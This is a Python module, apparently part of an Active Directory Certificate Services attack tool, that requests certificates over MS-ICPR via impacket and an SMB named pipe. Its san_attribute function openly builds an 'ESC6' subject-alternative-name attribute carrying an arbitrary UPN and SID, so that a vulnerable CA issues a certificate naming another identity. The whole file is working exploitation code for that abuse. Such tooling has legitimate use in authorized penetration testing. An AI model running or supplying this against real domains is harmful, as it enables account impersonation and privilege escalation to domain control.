from __future__ import annotations

import json
import logging
import sys
from collections.abc import Callable
from contextlib import suppress
from typing import Any

from impacket.dcerpc.v5 import icpr

from ce2t.models.certificate import Disposition
from ce2t.transport.rpc_worker import error_text, smb_rpc

CERT_PIPE = r"\cert"
# certsrv CR_DISP_* request dispositions.
DISPOSITIONS = {
    2: Disposition.DENIED,
    3: Disposition.ISSUED,
    5: Disposition.PENDING,
}


def request_certificate(payload: dict[str, Any]) -> dict[str, Any]:
    dce = None
    try:
        _, dce = smb_rpc(payload, CERT_PIPE)
        dce.connect()
        dce.bind(icpr.MSRPC_UUID_ICPR)
        request = icpr.CertServerRequest()
        request["dwFlags"] = 0
        request["pwszAuthority"] = icpr.checkNullString(payload["ca_name"])
        request["pdwRequestId"] = 0
        request["pctbAttribs"] = blob(
            icpr.checkNullString(attributes(payload)).encode("utf-16le")
        )
        request["pctbRequest"] = blob(bytes.fromhex(payload["csr"]))
        return outcome(dce.request(request))
    except Exception as exc:
        return failure(error_text("Certificate enrollment", exc))
    finally:
        if dce is not None:
            with suppress(Exception):
                dce.disconnect()


def attributes(payload: dict[str, Any]) -> str:
    """Newline-separated request attributes, shared by MS-ICPR and MS-WCCE."""
    values = [f"CertificateTemplate:{payload['template']}"]
    san = san_attribute(payload)
    if san:
        values.append(san)
    return "\n".join(values)


def san_attribute(payload: dict[str, Any]) -> str:
    """Build the ESC6 SAN attribute from upn= and url= pairs joined by '&'.

    Values must already be validated to exclude '&'.
    """
    if payload.get("san_channel", "both") not in ("attribute", "both"):
        return ""
    parts = []
    if payload.get("upn"):
        parts.append(f"upn={payload['upn']}")
    if payload.get("sid_uri"):
        parts.append(f"url={payload['sid_uri']}")
    return "san:" + "&".join(parts) if parts else ""


def outcome(response: Any) -> dict[str, Any]:
    """Map a CertServerRequest or ICertRequestD::Request reply; both name the fields alike."""
    certificate = b"".join(response["pctbEncodedCert"]["pb"])
    return {
        "disposition": DISPOSITIONS.get(
            int(response["pdwDisposition"]), Disposition.FAILED
        ).value,
        "request_id": int(response["pdwRequestId"]),
        "message": _text(response["pctbDispositionMessage"]),
        "certificate": certificate.hex() if certificate else None,
        "errors": [],
    }


def failure(error: str) -> dict[str, Any]:
    return {
        "disposition": Disposition.FAILED.value,
        "request_id": 0,
        "message": "",
        "certificate": None,
        "errors": [error],
    }


def blob(data: bytes) -> Any:
    value = icpr.CERTTRANSBLOB()
    value["cb"] = len(data)
    value["pb"] = data
    return value


def _text(value: Any) -> str:
    try:
        return b"".join(value["pb"]).decode("utf-16le").rstrip("\x00")
    except (UnicodeDecodeError, TypeError, KeyError):
        return ""


def run(enroll: Callable[[dict[str, Any]], dict[str, Any]]) -> None:
    """Worker entry point: JSON payload on stdin, redacted outcome JSON on stdout."""
    logging.disable(logging.CRITICAL)
    try:
        print(json.dumps(enroll(json.load(sys.stdin))))
    except Exception:
        print(json.dumps(failure("Certificate enrollment worker failed")))


if __name__ == "__main__":
    run(request_certificate)
